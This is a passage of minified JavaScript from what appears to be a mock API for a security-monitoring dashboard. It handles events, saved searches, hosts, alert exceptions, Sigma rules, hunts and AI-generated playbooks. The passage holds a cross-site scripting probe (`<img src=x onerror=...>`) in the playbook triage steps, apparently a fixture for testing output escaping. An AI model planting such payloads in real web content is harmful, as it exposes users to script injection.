e=Date.parse(n);if(e<t.from||e>t.to)continue;let o=Math.floor((e+i)/r)*r-i;a.set(o,(a.get(o)??0)+1)}return[...a.entries()].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t}))}function Xa(e,t=10){let n=new Map;for(let t of e)t!==void 0&&n.set(t,(n.get(t)??0)+1);return[...n.entries()].sort((e,t)=>t[1]-e[1]||e[0].localeCompare(t[0])).slice(0,t)}function Za(e,t){let n=La(t),r=e.events.filter(e=>Ra(e.ts,n)),i=e.alerts.filter(e=>Ra(e.lastSeen,n)),a=Object.fromEntries(Ue.map(e=>[e,i.filter(t=>t.level===e).length])),o=Object.fromEntries(ye.map(e=>[e,i.filter(t=>t.status===e).length])),s=new Map(e.rules.map(e=>[e.id,e]));return{events:r.length,alerts:{total:i.length,byLevel:a,byStatus:o},eventsOverTime:Ya(r.map(e=>e.ts),n,t),alertsOverTime:Ya(i.map(e=>e.lastSeen),n,t),topSourceIps:Xa(r.map(e=>e.srcIp)).map(([e,t])=>({ip:e,count:t})),topUsers:Xa(r.map(e=>e.user)).map(([e,t])=>({user:e,count:t})),topRules:Xa(i.map(e=>e.ruleId)).map(([e,t])=>{let n=s.get(e);return{ruleId:e,title:n?.title??e,level:n?.level??`informational`,count:t}})}}function Qa(e,t){let n=La(t),r=new Map,i=new Map;for(let t of e.rules)if(t.supported&&t.enabled)for(let e of t.techniques)r.set(e,(r.get(e)??0)+1),ei(t)&&i.set(e,(i.get(e)??0)+1);let a=new Map;for(let t of e.alerts)if(Ra(t.lastSeen,n))for(let e of t.techniques)a.set(e,(a.get(e)??0)+1);let o=e=>({id:e.id,name:e.name,url:e.url,rules:r.get(e.id)??0,waiting:i.get(e.id)??0,alerts:a.get(e.id)??0});return{tactics:e.attack.tactics.map(t=>{let n=e.attack.techniques.filter(e=>e.tactics.includes(t.shortname)),i=n.filter(e=>!e.subtechnique).sort((e,t)=>e.name.localeCompare(t.name)).flatMap(e=>[o(e),...n.filter(t=>t.subtechnique&&t.id.startsWith(`${e.id}.`)).filter(e=>r.has(e.id)||a.has(e.id)).sort((e,t)=>e.id.localeCompare(t.id)).map(o)]);return{id:t.id,shortname:t.shortname,name:t.name,techniques:i}})}}var $a=36e5,eo=e=>`01930f6e-8a4b-7c2d-9e1f-5ea4c${e.toString(16).padStart(7,`0`)}`,Z=[{id:eo(1),name:`Failed sign-ins`,q:`action:ssh_login outcome:failure`,createdBy:k,createdAt:new Date(Date.now()-50*$a).toISOString()},{id:eo(2),name:`Web errors without the health check`,q:`sc-status>=500 not "GET /health"`,createdBy:k,createdAt:new Date(Date.now()-3*$a).toISOString()}],to=10;function no(e){let t=Ee(e??``);if(t.ok)return;let{code:n,position:r}=t.error;return T(400,`Bad Request`,`Invalid query`,[{path:`q`,message:`${oe[n]} (character ${r+1})`}])}function ro(e){let t=(t,n,r)=>_.get(t,({request:t})=>{let i=n.safeParse(D(t));return i.success?no(i.data.q)??r(e(),i.data):E(i.error)});return[t(`/api/events`,Te,(e,t)=>v.json(Ha(e,t))),t(`/api/events/values`,se,(e,t)=>v.json(Ua(e,t))),t(`/api/events/histogram`,he,(e,t)=>v.json(Wa(e,t))),t(`/api/events/export`,ge,(e,t)=>{let{items:n}=Ha(e,{...t,limit:200});return new v(n.map(e=>`${JSON.stringify(e)}\n`).join(``),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="events.ndjson"`}})}),_.get(`/api/events/:id`,({params:t})=>{let n=g.safeParse(t);if(!n.success)return E(n.error);let r=e().events.find(e=>e.id===n.data.id);return r?v.json(r):T(404,`Not Found`,`No such event.`)}),_.get(`/api/searches`,()=>v.json({items:[...Z].sort((e,t)=>e.name.toLowerCase()<t.name.toLowerCase()?-1:1)})),_.post(`/api/searches`,async({request:e})=>{let t=He.safeParse(await O(e));if(!t.success)return E(t.error);let n=no(t.data.q);if(n)return n;let{name:r,q:i}=t.data;if(Z.some(e=>e.name.toLowerCase()===r.toLowerCase()))return T(409,`Conflict`,`A saved search with this name exists`);to+=1;let a={id:eo(to),name:r,q:i,createdBy:N(),createdAt:new Date().toISOString()};return Z=[...Z,a],L({actor:N(),action:`search.save`,target:a.id,details:{name:r,q:i}}),v.json(a,{status:201})}),_.delete(`/api/searches/:id`,({params:e})=>{let t=g.safeParse(e);if(!t.success)return E(t.error);let n=Z.find(({id:e})=>e===t.data.id);return n?(Z=Z.filter(({id:e})=>e!==n.id),L({actor:N(),action:`search.delete`,target:n.id,details:{name:n.name,q:n.q}}),new v(null,{status:204})):T(404,`Not Found`,`Saved search not found`)})]}var io=6e4;function Q(e){return{sources:[],firstSeenAt:null,lastSeenAt:null,lastEventAt:null,lagSeconds:null,eventsLast24h:0,linesRejected:0,silentAfterSeconds:_e,note:null,declared:!1,status:`ok`,...e}}function ao(e=Date.now()){let t=t=>new Date(e-t*io).toISOString();return[Q({name:`bastion-01`,sources:[`linux_auth`],firstSeenAt:t(12960),lastSeenAt:t(1),lastEventAt:t(1.05),lagSeconds:3,eventsLast24h:1210}),Q({name:qn,sources:[`linux_auth`],firstSeenAt:t(43200),lastSeenAt:t(Jn),lastEventAt:t(Jn+1),lagSeconds:60,declared:!0,note:fr(`Standby database`,w.script),status:`silent`}),Q({name:`laptop-07`,sources:[`windows_event`],firstSeenAt:t(28800),lastSeenAt:t(4320),lastEventAt:t(4322),lagSeconds:120,silentAfterSeconds:null,declared:!0,note:`Comes and goes`}),Q({name:`new-host-01`,declared:!0,status:`waiting`}),Q({name:`web-01`,sources:[`linux_auth`,`nginx_access`],firstSeenAt:t(12960),lastSeenAt:t(2),lastEventAt:t(2.2),lagSeconds:12,eventsLast24h:8450,silentAfterSeconds:3600,declared:!0}),Q({name:`WS-0187`,sources:[`windows_event`],firstSeenAt:t(8640),lastSeenAt:t(6),lastEventAt:t(6.5),lagSeconds:30,eventsLast24h:412,linesRejected:3})]}var oo=ao();function so(e,t,n){return v.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}async function co(e){try{return await e.json()}catch{return}}function lo(e,t){let n=Xe(t);return[`# Fluent Bit configuration for ${e.host.name}, made by Centinela (mock).`,`#    ${n.protect}`,`pipeline:`,`  outputs:`,...e.token.sources.map(t=>[`    - name: http`,`      uri: "/api/ingest?source=${t}&host=${e.host.name}&ack=stored"`,`      header: "Authorization Bearer ${e.secret}"`].join(`
`)),``].join(`
`)}function uo(){return[_.get(`/api/hosts`,()=>M()?v.json({items:[...oo].sort((e,t)=>e.name.localeCompare(t.name))}):so(401,`Unauthorized`,`Sign in to continue`)),_.patch(`/api/hosts/:name`,async({params:e,request:t})=>{if(!M())return so(401,`Unauthorized`,`Sign in to continue`);let n=Qe.safeParse(e.name),r=Se.safeParse(await co(t));if(!n.success||!r.success)return so(400,`Bad Request`,`Invalid body`);let i=oo.find(e=>e.name===n.data);return i?(r.data.silentAfterSeconds!==void 0&&(i.silentAfterSeconds=r.data.silentAfterSeconds),r.data.note!==void 0&&(i.note=r.data.note),i.declared=!0,L({actor:N(),action:`host.update`,target:i.name,details:{...r.data}}),v.json(i)):so(404,`Not Found`,`Host not found`)}),_.post(`/api/hosts`,async({request:e})=>{if(!M())return so(401,`Unauthorized`,`Sign in to continue`);let t=Pe.safeParse(await co(e));if(!t.success)return so(400,`Bad Request`,`Invalid body`);let{name:n,system:r,sources:i}=t.data,a=oo.find(e=>e.name===n);a||(a=Q({name:n,declared:!0,status:`waiting`}),oo.push(a));let{token:o,secret:s}=Ur({label:`host ${n}`.slice(0,100),sources:i,hosts:[n.replace(/[A-Z]+/g,e=>e.toLowerCase())]});L({actor:N(),action:`host.create`,target:n,details:{system:r,sources:i,token:o.id}});let c={host:a,token:o,secret:s},l={...c,config:{filename:`fluent-bit.yaml`,text:lo(c,r)}};return v.json(l,{status:201})})]}var fo=864e5,$=e=>new Date(Date.now()+e*fo).toISOString(),po=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,mo=`0f6a3c1e-7b1d-4c2e-9a10-5d2e3f4a5b04`,ho,go=10,_o=()=>[{id:po(1),ruleId:null,ruleTitle:null,conditions:[{field:`source.ip`,kind:`network`,values:[`10.20.0.0/28`]}],reason:`Escáner de vulnerabilidades de la oficina: corre cada lunes.`,createdBy:k,createdAt:$(-27),until:$(3),state:`active`,endedBy:null,endedAt:null,leftOut:1204,lastLeftOut:$(-.2)},{id:po(2),ruleId:mo,ruleTitle:null,conditions:[{field:`user.name`,kind:`is`,values:[`practicante`]},{field:`sudo.command`,kind:`starts`,values:[`/usr/bin/apt `]}],reason:`Prácticas de administración de sistemas, hasta que acabe el ciclo.`,createdBy:k,createdAt:$(-10),until:$(80),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null},{id:po(3),ruleId:mo,ruleTitle:null,conditions:[{field:`host.name`,kind:`is`,values:[`db-01`,`db-02`]}],reason:fr(`Mudanza de las bases de datos.`,w.img),createdBy:`ana`,createdAt:$(-60),until:$(30),state:`ended`,endedBy:k,endedAt:$(-20),leftOut:1,lastLeftOut:$(-21)}],vo=()=>ho??=_o(),yo=e=>e.split(`.`).reduce((e,t)=>e*256+Number(t),0);function bo(e,t){let[n=``,r=`32`]=t.split(`/`),i=2**(32-Number(r));return Math.floor(yo(e)/i)===Math.floor(yo(n)/i)}function xo({field:e,kind:t,values:n},r){let i=r.get(e.toLowerCase());return i!==void 0&&n.some(e=>{let n=e.toLowerCase();switch(t){case`is`:return i===n;case`starts`:return i.startsWith(n);case`ends`:return i.endsWith(n);case`contains`:return i.includes(n);case`network`:return bo(i,n)}})}function So(e,t){if(t.ruleType===`correlation`){let e=(t.groupKey??``).split(`,`).map(e=>e.split(`=`));return[new Map(e.map(([e=``,t=``])=>[e,t.toLowerCase()]))]}let n=new Set(e.alertEvents.get(t.id));return e.events.filter(e=>n.has(e.id)).map(({fields:e,host:t,user:n,srcIp:r})=>new Map(Object.entries({"host.name":t,"user.name":n,"source.ip":r,...e}).map(([e,t])=>[e.toLowerCase(),String(t).toLowerCase()])))}function Co(e,t,n){let r=e.alerts.filter(e=>e.ruleType!==`system`&&(t===null||e.ruleId===t)&&e.lastSeen>=$(-30)),i=r.filter(t=>{let r=So(e,t);return r.length>0&&r.every(e=>n.every(t=>xo(t,e)))}),a=i.filter(e=>e.status!==`closed`);return{reach:{alerts:r.length,looked:r.length,covered:i.length,open:a.length},open:a}}function wo(e,t){let n=new Map;for(let r of e)n.set(t(r),[...n.get(t(r))??[],r]);return n}function To(e,t){let n=e.alerts.filter(e=>e.ruleType!==`system`&&e.lastSeen>=$(-t)),r=[...wo(n,e=>e.ruleId)].filter(([,e])=>e.length>1).map(([t,n])=>{let r=e.rules.find(e=>e.id===t),i=vo().filter(e=>e.ruleId===t&&e.state===`active`),a=[`host`,`user`,`ip`].flatMap(e=>{let[t]=[...wo(n.flatMap(t=>t.entities[`${e}s`]),e=>e)].map(([e,t])=>[e,t.length]).sort((e,t)=>t[1]-e[1]);return t&&t[1]*2>n.length?[{what:e,value:t[0],alerts:t[1]}]:[]}),o=n.filter(e=>e.status===`closed`);return{id:t,title:n[0]?.ruleTitle??``,type:n[0]?.ruleType===`correlation`?`correlation`:`sigma`,level:r?.level??null,enabled:r?.enabled??!1,alerts:n.length,matches:n.reduce((e,t)=>e+t.count,0),closed:o.length,harmless:o.filter(e=>e.resolution!==`true_positive`).length,often:a.sort((e,t)=>t.alerts-e.alerts),exceptions:i.length,leftOut:i.reduce((e,t)=>e+t.leftOut,0)}});return r.sort((e,t)=>t.alerts-e.alerts||t.matches-e.matches||(e.id<t.id?-1:1)),{days:t,from:$(-t),alerts:n.length,rules:r.slice(0,10)}}function Eo(e){let t=t=>e().rules.find(e=>e.id===t)?.title??null,n=e=>({...e,ruleTitle:t(e.ruleId)}),r=e=>{let t=g.safeParse(e);return vo().find(e=>e.id===t.data?.id)},i=()=>T(404,`Not Found`,`Exception not found`);return[_.get(`/api/exceptions`,({request:e})=>{let t=p.safeParse(D(e));if(!t.success)return E(t.error);let{ruleId:r,state:i}=t.data,a=vo().filter(e=>e.state===`active`==(i===`active`)).filter(e=>r===void 0||e.ruleId===null||e.ruleId===r).sort((e,t)=>e.until<t.until?-1:1);return v.json({items:a.map(n)})}),_.post(`/api/exceptions/reach`,async({request:t})=>{let n=fe.safeParse(await O(t));return n.success?v.json(Co(e(),n.data.ruleId,n.data.conditions).reach):E(n.error)}),_.post(`/api/exceptions`,async({request:r})=>{let i=it.safeParse(await O(r));if(!i.success)return E(i.error);let{ruleId:a,conditions:o,reason:s,days:c,closeOpen:l}=i.data,u=l?Co(e(),a,o).open:[];for(let e of u)e.status=`closed`,e.resolution=`false_positive`,e.note??=s;let d={id:po(go+=1),ruleId:a,ruleTitle:null,conditions:o,reason:s,createdBy:N(),createdAt:$(0),until:$(c),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null};return vo().push(d),L({actor:N(),action:`exception.create`,target:d.id,details:{rule:t(a),reason:s,until:d.until}}),v.json({exception:n(d),closed:u.length},{status:201})}),_.patch(`/api/exceptions/:id`,async({params:e,request:t})=>{let a=u.safeParse(await O(t));if(!a.success)return E(a.error);let o=r(e);return o?o.state===`ended`?T(409,`Conflict`,`This exception was ended`):(o.reason=a.data.reason??o.reason,a.data.days!==void 0&&(o.until=$(a.data.days),o.state=`active`),v.json(n(o))):i()}),_.post(`/api/exceptions/:id/end`,({params:e})=>{let t=r(e);return t?(t.state!==`ended`&&(t.state=`ended`,t.endedBy=N(),t.endedAt=$(0)),v.json(n(t))):i()}),_.get(`/api/noise`,({request:t})=>{let n=qe.safeParse(D(t));return n.success?v.json(To(e(),n.data.days)):E(n.error)})]}var Do=new Map;function Oo(e){let t=Do.get(e),[n]=t??[],r=t?.at(-1);return n===void 0||r===void 0||n.source===null?null:{version:n.version,createdBy:r.writtenBy,createdAt:r.writtenAt,changedBy:n.writtenBy,changedAt:n.writtenAt}}var ko=/^([a-z_-]+):\s*(.*)$/i,Ao=new Set([`title`,`id`,`name`,`related`,`status`,`description`,`references`,`author`,`date`,`modified`,`tags`,`logsource`,`detection`,`correlation`,`falsepositives`,`level`,`license`]),jo=e=>e.trim().replace(/^(['"])(.*)\1$/,`$2`);function Mo(e){let t={tops:new Map,under:new Map,selections:new Map,condition:null},n=``;for(let[r,i]of e.split(`
`).entries()){let e=r+1;if(/^\s*(#.*)?$/.test(i))continue;let[,a,o=``]=ko.exec(i)??[];a===void 0?t.under.set(n,[...t.under.get(n)??[],{text:i,line:e}]):(n=a,t.tops.set(a,{value:jo(o),line:e}))}let r=[];for(let{text:e,line:n}of t.under.get(`detection`)??[]){let[,i=``,a=``]=/^\s*([^:]+?):(?:\s+(.*))?$/.exec(e)??[];/^\s*- /.test(e)?r.at(-1)?.values.push(jo(e.replace(/^\s*- /,``))):i===`condition`?t.condition={text:a,line:n}:/^\s{4}\S/.test(e)?t.selections.set(i,r=[]):r.push({key:i,values:a===``?[]:[jo(a)]})}return t}var No=e=>e.split(/[\s()]+/).filter(e=>!/^(and|or|not|of|them|all|\d*)$/i.test(e));function Po(e,t,n){let r=[],i=(e,t,n={})=>r.push({severity:e,code:t,detail:null,suggestion:null,line:null,...n}),{tops:a,selections:o,condition:s}=e;for(let[e,{line:t}]of a)Ao.has(e)||i(`warning`,`key`,{detail:e,line:t});let c=a.has(`correlation`),l=c?[]:[`logsource`,`detection`];for(let t of[`title`,`id`,...l,`level`]){let n=a.get(t);(n===void 0||n.value===``&&!e.under.has(t))&&i(`error`,`missing`,{detail:t,line:n?.line??null})}let u=a.get(`level`);if(u?.value&&!we.safeParse(u.value).success){let e=Ue.find(e=>e[0]===u.value[0])??null;i(`error`,`level`,{detail:u.value,suggestion:e,line:u.line})}let d=a.get(`id`);if(d?.value){let{value:e,line:r}=d,a=n.find(n=>n.id===e&&n.id!==t);t!==void 0&&e!==t?i(`error`,`id-changed`,{detail:t,line:r}):a&&i(`error`,`id-taken`,{detail:a.title,line:r})}if(!c&&a.has(`detection`)){s===null&&i(`error`,`missing`,{detail:`condition`});for(let e of No(s?.text??``))e.includes(`*`)||o.has(e)||i(`error`,`condition-name`,{detail:e,line:s?.line??null})}return r.sort((e,t)=>(e.line??1/0)-(t.line??1/0))}function Fo(e,{attack:t}){let n=t=>e.tops.get(t)?.value||null,r=t=>(e.under.get(t)??[]).map(({text:e})=>jo(e.replace(/^\s*- /,``))),i=Object.fromEntries((e.under.get(`logsource`)??[]).map(({text:e})=>e.split(`:`).map(e=>e.trim()))),a=Ke(r(`tags`)),o=n(`id`)??``,s=r(`references`).find(e=>e.startsWith(`https://github.com/SigmaHQ/`));return{id:o,name:n(`name`),title:n(`title`)??``,description:n(`description`),type:e.tops.has(`correlation`)?`correlation`:`sigma`,level:we.catch(`medium`).parse(n(`level`)),status:`experimental`,author:n(`author`),references:r(`references`),date:n(`date`),modified:n(`modified`),tags:r(`tags`),techniques:a,tactics:t.tacticsFor(a),logsource:e.tops.has(`correlation`)?null:i,falsepositives:r(`falsepositives`),origin:`own`,path:`rules/own/${o}.yml`,url:s??null,license:s===void 0?null:`DRL-1.1`,supported:!0,unsupportedReason:null,buildingBlock:!1,enabled:!1}}var Io=(e,t)=>t.logsources.some(t=>[`product`,`category`,`service`].every(n=>e.logsource?.[n]===void 0||e.logsource[n]===t[n]));function Lo(e,t,n){let r=Mo(t),i=Po(r,n,e.rules),a=Fo(r,e),o=e.events.filter(e=>Io(a,e)).slice(0,50),s=new Set(o.flatMap(({fields:e})=>Object.keys(e))),c=ei(a)||a.type===`sigma`&&o.length===0,l=(r.under.get(`correlation`)??[]).map(({text:e})=>jo(e.replace(/^\s*- /,``))),{product:u}=a.logsource??{},d=u===`windows`?`windows_sysmon`:`linux_logs`;return{problems:i,rule:i.some(({severity:e})=>e===`error`)?null:a,logs:a.type===`sigma`?{arrive:!c,feeds:c?[d]:[]}:null,silences:e.rules.filter(e=>l.includes(e.id)||e.name&&l.includes(e.name)).map(({id:e,title:t})=>({id:e,title:t})),fields:[...s].sort()}}function Ro(e,{key:t,values:n}){let r=e.toLowerCase();return n.some(e=>{let n=e.toLowerCase();return t.includes(`|contains`)?r.includes(n):t.includes(`|startswith`)?r.startsWith(n):t.includes(`|endswith`)?r.endsWith(n):r===n})}function zo(e,t,n){let r=new Map(Object.entries(n.fields).map(([e,t])=>[e.toLowerCase(),String(t)])),i=[...e.selections].map(([t,n])=>{let i=n.map(e=>{let t=r.get((e.key.split(`|`)[0]??``).toLowerCase())??null;return{key:e.key,matched:t!==null&&Ro(t,e),said:t}}),a=RegExp(`\\bnot\\s+(\\d+ of )?${t}\\b`).test(e.condition?.text??``);return{name:t,matched:i.every(({matched:e})=>e),leavesOut:a,items:i}}),a=!Io(t,n);return{event:n,matched:!a&&i.every(e=>e.matched!==e.leavesOut),otherLogs:a,parts:a?[]:i}}function Bo(e,t,n){let r=e.events.map(e=>zo(t,n,e)).filter(({otherLogs:e})=>!e),i=r.filter(({matched:e})=>e),a=({parts:e})=>e.flatMap(({items:e})=>e).filter(({matched:e})=>e).length,[o]=r.toSorted((e,t)=>a(t)-a(e)),s=o===void 0?[]:[o];return{hours:168,matched:i.length,times:i.slice(0,5).map(({event:e})=>e.ts),examples:i.length>0?i.slice(0,5):s}}var Vo={en:[`Say in a few words what it detects`,`What it looks for and why it matters`],es:[`Di en pocas palabras qué detecta`,`Qué busca y por qué importa`]};function Ho(e,t={product:`linux`,service:`sshd`},n=[[`event.outcome`,`failure`]]){let[r,i]=Vo[e];return[`# ${r}`,`title: `,`id: ${pt()}`,`status: experimental`,`# ${i}`,`description: `,`author: ${N()}`,`date: ${new Date().toISOString().slice(0,10)}`,`logsource:`,...Object.entries(t).map(([e,t])=>`    ${e}: ${String(t)}`),`detection:`,`    selection:`,...n.map(([e,t])=>`        ${e}: '${String(t).replaceAll(`'`,`''`)}'`),`    condition: selection`,`level: medium`,``].join(`
`)}var Uo=(e,{id:t,title:n,url:r})=>e.replace(/^title:.*$/m,`title: ${n} (copy)`).replace(/^id:.*$/m,`id: ${pt()}\nrelated:\n    - id: ${t}\n      type: derived`).replace(/^references:$/m,r===null?`references:`:`license: DRL-1.1\nreferences:\n    - ${r}`),Wo=(e,t)=>T(409,`Conflict`,`The rule was not changed`,t.map(t=>({path:e,message:t})));function Go(e,t,n,r){let i=Fo(Mo(t),e),a=Do.get(i.id)??[],o=e.rules.find(({id:e})=>e===i.id),s={...i,enabled:o?.enabled??!1};e.rules=[...e.rules.filter(({id:e})=>e!==s.id),s].sort(gr),e.ruleSources.set(s.id,t);let c=(a[0]?.version??0)+1;return Do.set(s.id,[{version:c,source:t,writtenBy:n,writtenAt:r},...a]),s}function Ko(e,t,{by:n=N(),at:r=new Date().toISOString()}={}){return Go(e,t,n,r)}function qo(e){let t=({id:t,name:n})=>{let r=e();return r.rules.filter(e=>e.origin===`own`&&e.type===`correlation`&&e.id!==t).filter(e=>{let i=r.ruleSources.get(e.id)??``;return i.includes(t)||n!==null&&i.includes(n)}).map(({title:e})=>e)},n=({problems:e})=>e.filter(({severity:e})=>e===`error`).map(({code:e,detail:t})=>({path:`source`,message:`${e} (${t??``})`}));function r(t,n){let r=Ye.safeParse(t);if(!r.success)return E(r.error);let i=e().rules.find(({id:e})=>e===r.data.id);if(!i)return T(404,`Not Found`,`Rule not found`);let a=Oo(i.id);return a===null?Wo(`not-own`,[`not one of the dashboard`]):n(i,a)}let i=(e,t)=>L({actor:N(),action:e,target:t.id,details:{title:t.title}});return[_.get(`/api/rules/new`,({request:t})=>{let n=nt.safeParse(D(t));if(!n.success)return E(n.error);let{from:r,event:i,language:a}=n.data,o=e();if(r!==void 0){let e=o.rules.find(({id:e})=>e===r),t=o.ruleSources.get(r);return!e||t===void 0?T(404,`Not Found`,`Rule not found`):v.json({source:Uo(t,e)})}if(i===void 0)return v.json({source:Ho(a)});let s=o.events.find(({id:e})=>e===i);if(!s)return T(404,`Not Found`,`Event not found`);let c=Object.entries(s.fields).filter(([,e])=>e!==null);return v.json({source:Ho(a,s.logsources[0],c.slice(0,3))})}),_.post(`/api/rules/check`,async({request:t})=>{let n=Ae.safeParse(await O(t));return n.success?v.json(Lo(e(),n.data.source,n.data.id)):E(n.error)}),_.post(`/api/rules/try`,async({request:t})=>{let r=be.safeParse(await O(t));if(!r.success)return E(r.error);let i=e(),{source:a,id:o,with:s}=r.data,c=n(Lo(i,a,o));if(c.some(({message:e})=>e!==`missing (title)`))return T(400,`Bad Request`,`The rule cannot run`,c);let l=Mo(a),u=Fo(l,i);if(s.kind===`recent`)return v.json(Bo(i,l,u));if(s.kind===`line`)return T(400,`Bad Request`,`The line cannot be read`,[{path:`with.text`,message:`the mock does not read lines`}]);let d=i.events.find(e=>e.id===s.id);if(!d)return T(404,`Not Found`,`Event not found`);let f=zo(l,u,d),p=+!!f.matched;return v.json({hours:null,matched:p,times:[],examples:[f]})}),_.post(`/api/rules`,async({request:t})=>{let r=Me.safeParse(await O(t));if(!r.success)return E(r.error);let a=n(Lo(e(),r.data.source));if(a.length>0)return T(400,`Bad Request`,`The rule cannot run`,a);let o=Ko(e(),r.data.source);return i(`rule.create`,o),v.json(o,{status:201})}),_.put(`/api/rules/:id`,async({params:t,request:a})=>{let o=Be.safeParse(await O(a));if(!o.success)return E(o.error);let{source:s,version:c}=o.data;return r(t,(t,r)=>{if(r.version!==c)return Wo(`changed`,[`somebody changed it`]);let a=n(Lo(e(),s,t.id));if(a.length>0)return T(400,`Bad Request`,`The rule cannot run`,a);if(s===e().ruleSources.get(t.id))return v.json(t);let o=Ko(e(),s);return i(`rule.edit`,o),v.json(o)})}),_.delete(`/api/rules/:id`,({params:n})=>r(n,(n,r)=>{let a=t(n);if(a.length>0)return Wo(`breaks`,a);let o=e();o.rules=o.rules.filter(({id:e})=>e!==n.id),o.ruleSources.delete(n.id);let s=new Date().toISOString(),c={version:r.version+1,source:null,writtenBy:N()};return Do.set(n.id,[{...c,writtenAt:s},...Do.get(n.id)??[]]),i(`rule.delete`,n),new v(null,{status:204})})),_.get(`/api/rules/:id/versions`,({params:e})=>r(e,e=>v.json({items:Do.get(e.id)??[]})))]}var Jo=new Map;function Yo(e,t,n,r){let i=new Map(e.events.map(e=>[e.id,e])),a=e.alerts.filter(e=>e.ruleId===t.id),o=a.flatMap(({id:t})=>e.alertEvents.get(t)??[]).flatMap(e=>i.get(e)??[]).filter(({ts:e})=>e>=n.from&&Date.parse(e)<=r).sort((e,t)=>e.ts<t.ts?1:-1),s=new Map,c=ft[n.bucket],l=n.utcOffset*6e4;for(let{ts:e}of o){let t=Math.floor((Date.parse(e)+l)/c)*c-l;s.set(t,(s.get(t)??0)+1)}let u=r>=Date.parse(n.to);return{...n,state:u?`done`:`running`,doneTo:new Date(r).toISOString(),events:o.length*3,matches:o.length,alerts:o.length===0?0:a.length,firstMatch:o.at(-1)?.ts??null,lastMatch:o[0]?.ts??null,overTime:[...s].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t})),found:o.slice(0,50).map(e=>({t:e.ts,silentSince:null,events:1,event:e})),endedAt:u?new Date().toISOString():null}}var Xo=({from:e,to:t,utcOffset:n})=>({from:new Date(e).toISOString(),to:new Date(t).toISOString(),state:`running`,doneTo:new Date(e).toISOString(),events:0,matches:0,alerts:0,leftOut:0,firstMatch:null,lastMatch:null,bucket:Date.parse(t)-Date.parse(e)>3*ft[`1d`]?`1d`:`1h`,utcOffset:n,overTime:[],found:[],startedBy:N(),startedAt:new Date().toISOString(),endedAt:null});function Zo(e){function t(t){let n=Ye.safeParse(t);return n.success?e().rules.find(({id:e})=>e===n.data.id)??T(404,`Not Found`,`Rule not found`):E(n.error)}let n=e=>({hunt:Jo.get(e.id)??null}),r=(e,{id:t,title:n})=>L({actor:N(),action:e,target:t,details:{title:n}});return[_.get(`/api/rules/:id/hunt`,({params:r})=>{let i=t(r);if(i instanceof v)return i;let a=Jo.get(i.id);if(a?.state===`running`){let[t,n,r]=[a.from,a.to,a.doneTo].map(e=>Date.parse(e)),o=Math.min(n??0,(r??0)+((n??0)-(t??0))/4);Jo.set(i.id,Yo(e(),i,a,o))}return v.json(n(i))}),_.post(`/api/rules/:id/hunt`,async({params:e,request:i})=>{let a=t(e);if(a instanceof v)return a;let s=o.safeParse(await O(i));return s.success?a.supported?[...Jo.values()].some(({state:e})=>e===`running`)?T(409,`Conflict`,`Another hunt is running`):(Jo.set(a.id,Xo(s.data)),r(`hunt.start`,a),v.json(n(a),{status:201})):T(409,`Conflict`,`The engine cannot run this rule`):E(s.error)}),_.post(`/api/rules/:id/hunt/stop`,({params:e})=>{let i=t(e);if(i instanceof v)return i;let a=Jo.get(i.id);return a?.state===`running`&&(Jo.set(i.id,{...a,state:`stopped`,endedAt:new Date().toISOString()}),r(`hunt.stop`,i)),v.json(n(i))})]}var Qo=`<img src=x onerror="alert(1)"> Check the parent process.`,$o={en:{summary:e=>`The rule "${e}" matched. Confirm whether the activity was expected.`,detects:e=>e,matters:`Unexpected activity of this kind often precedes privilege escalation or persistence.`,triage:[`Review the full event and the fields the rule uses.`,Qo,`Look for related alerts on the same host within 15 minutes.`],response:[`Confirm with the system owner.`,`Contain the host if the activity is not explained.`],severity:e=>`Level ${e} reflects how specific the rule is.`,noFalsePositives:`Administrative activity.`},es:{summary:e=>`La regla "${e}" coincidió. Confirma si la actividad era esperada.`,detects:()=>`Eventos que coinciden con las condiciones de la regla.`,matters:`Una actividad inesperada de este tipo suele preceder a una escalada de privilegios o a persistencia.`,triage:[`Revisa el evento completo y los campos que usa la regla.`,Qo,`Busca alertas relacionadas en el mismo host en 15 minutos.`],response:[`Confirma con el responsable del sistema.`,`Contén el equipo si la actividad no tiene explicación.`],severity:e=>`El nivel ${e} refleja lo específica que es la regla.`,noFalsePositives:`Actividad administrativa.`}};function es(e,t){if(e.origin!==`sigmahq`||e.path===`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`)return null;let n=$o[t];return{ruleId:e.id,lang:t,playbook:{summary:n.summary(e.title),whatItDetects:n.detects(e.description??e.title),whyItMatters:n.matters,triageSteps:[...n.triage],falsePositives:e.falsepositives.length>0?e.falsepositives:[n.noFalsePositives],responseSteps:[...n.response],severityRationale:n.severity(e.level)},rule:{title:e.title,author:e.author,url:e.url,license:e.license},generated:{tool:`content-pack/1`,model:`a-model`,at:`2026-10-26T02:47:30+00:00`,review:`unreviewed`,notice:`AI-generated content. Review it before relying on it.`},ruleChanged:null}}function ts(e,t){let n=performance.now(),r=t.split(`
`),i=e===`linux_auth`?e=>/^\S+\s+\S+\s+\S+[^:]*:/.test(e):e===`sysmon`||e===`windows_event`||e===`journald`||e===`m365_audit`?e=>e.trimStart().startsWith(`{`):e===`syslog`||e===`fortigate`?e=>/^\s*[<{]/.test(e):e===`sysmon_linux`?e=>e.includes(`<Event>`):e=>/^\S+ \S+ \S+ \[[^\]]+\] "/.test(e),a=0,o=0,s=[];return r.forEach((t,n)=>{let r=t.replace(/\r$/,``);r.trim()!==``&&(i(r)?a+=1:(o+=1,s.length<20&&s.push({line:n+1,reason:e===`linux_auth`?`not a syslog line`:`not an access log line`})))}),{accepted:a,rejected:o,rejections:s,alertsCreated:0,alertsUpdated:0,durationMs:Math.round((performance.now()-n)*100)/100,pending:0,late:0}}function ns(e){return[Ir,...Wr(),...Ti(e),...uo(),...fa(e),...Ji(),...qo(e),...Zo(e),...Eo(e),...Qr(),...Ii(),_.get(`/api/health`,()=>v.json({status:`ok`,db:`ok`,version:`0.1.0-mock`})),...ro(e),_.get(`/api/alerts`,({request:t})=>{let n=Je.safeParse(D(t));return 